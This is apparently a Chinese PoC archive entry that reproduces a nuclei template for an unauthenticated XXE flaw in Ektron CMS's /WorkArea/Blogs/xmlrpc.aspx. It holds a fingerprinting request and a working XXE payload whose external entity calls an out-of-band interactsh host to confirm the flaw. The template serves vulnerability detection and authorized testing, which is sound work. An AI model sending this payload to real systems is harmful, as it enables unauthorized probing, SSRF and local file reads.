---
title: 'ektron-blog-xmlrpc-xxe: Ektron CMS Blogs xmlrpc.aspx - XML External Entity Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ektron CMS
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ektron-blog-xmlrpc-xxe.yaml
biupoc_url: https://poc.biu.life/ti/4zChv9MVGpRQy7o5Jkd4ZP2aUOnQiULADLCU2De7XFWQ8heqjYmocB3VbcCw7Gjt7iKfYi68L17xs7KsEY_OuBM1tXEvfRkx-JbqapvEyP1biIVX5OWcwS-6cq8fK_L_5o4n
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ektron-blog-xmlrpc-xxe.yaml
- https://pentest-tools.com/vulnerabilities-exploits/ektron-cms-blogs-xmlrpcaspx-xml-external-entity-injection_28654
- https://www.invicti.com/web-application-vulnerabilities/ektron-cms-multiple-vulnerabilities
- https://www.exploit-db.com/exploits/21085
- https://cve.imfht.com/poc_detail/b41cae00f66a8f75b8e82aae14c6a9893d374276
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
---

# ektron-blog-xmlrpc-xxe: Ektron CMS Blogs xmlrpc.aspx - XML External Entity Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4zChv9MVGpRQy7o5Jkd4ZP2aUOnQiULADLCU2De7XFWQ8heqjYmocB3VbcCw7Gjt7iKfYi68L17xs7KsEY_OuBM1tXEvfRkx-JbqapvEyP1biIVX5OWcwS-6cq8fK_L_5o4n) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ektron CMS
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detects XML External Entity (XXE) vulnerability in Ektron CMS Blogs component (/WorkArea/Blogs/xmlrpc.aspx). Allows unauthenticated attackers to read local files or perform SSRF.

## PoC

```yaml
id: ektron-blog-xmlrpc-xxe

info:
  name: Ektron CMS Blogs xmlrpc.aspx - XML External Entity Injection
  author: pussycat0x
  severity: high
  description: |
    Detects XML External Entity (XXE) vulnerability in Ektron CMS Blogs component (/WorkArea/Blogs/xmlrpc.aspx). Allows unauthenticated attackers to read local files or perform SSRF.
  reference:
    - https://www.exploit-db.com/exploits/21085
    - https://packetstormsecurity.com/files/116259/Ektron-CMS-8.5.0-File-Upload-XXE-Injection.html
    - https://www.acunetix.com/vulnerabilities/web/ektron-cms-multiple-vulnerabilities
  classification:
    cwe-id: CWE-611,CWE-918
  metadata:
    verified: false
    max-request: 2
    shodan-query: http.html:"EktronClientManager"
  tags: xxe,ektron,cms,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "EktronClientManager")'
        condition: and
        internal: true

  - raw:
      - |
        POST /WorkArea/Blogs/xmlrpc.aspx HTTP/1.1
        Host: {{Hostname}}

        <!DOCTYPE scan [<!ENTITY test SYSTEM "http://{{interactsh-url}}">]>
        <scan>&test;</scan>

    matchers:
      - type: dsl
        dsl:
          - contains(interactsh_protocol, "dns")
          - status_code == 200 || status_code == 500
        condition: and
# digest: 4a0a00473045022100a56d2d8bb1fb1c11f8730497a5a45e13c763401acbc94b2f5ec746bc7d2241c3022072de8758bc5360ac317ee2305995188bf522327003efaeb9667d875e005cb0fe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_ektron-blog-xmlrpc-xxe-ektron-cms-blogs-xmlrpc-aspx-xml-external-entity-injection.yaml`](../../pocs/2026/2026_ektron-blog-xmlrpc-xxe-ektron-cms-blogs-xmlrpc-aspx-xml-external-entity-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ektron-blog-xmlrpc-xxe.yaml
- https://pentest-tools.com/vulnerabilities-exploits/ektron-cms-blogs-xmlrpcaspx-xml-external-entity-injection_28654
- https://www.invicti.com/web-application-vulnerabilities/ektron-cms-multiple-vulnerabilities
- https://www.exploit-db.com/exploits/21085
- https://cve.imfht.com/poc_detail/b41cae00f66a8f75b8e82aae14c6a9893d374276
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
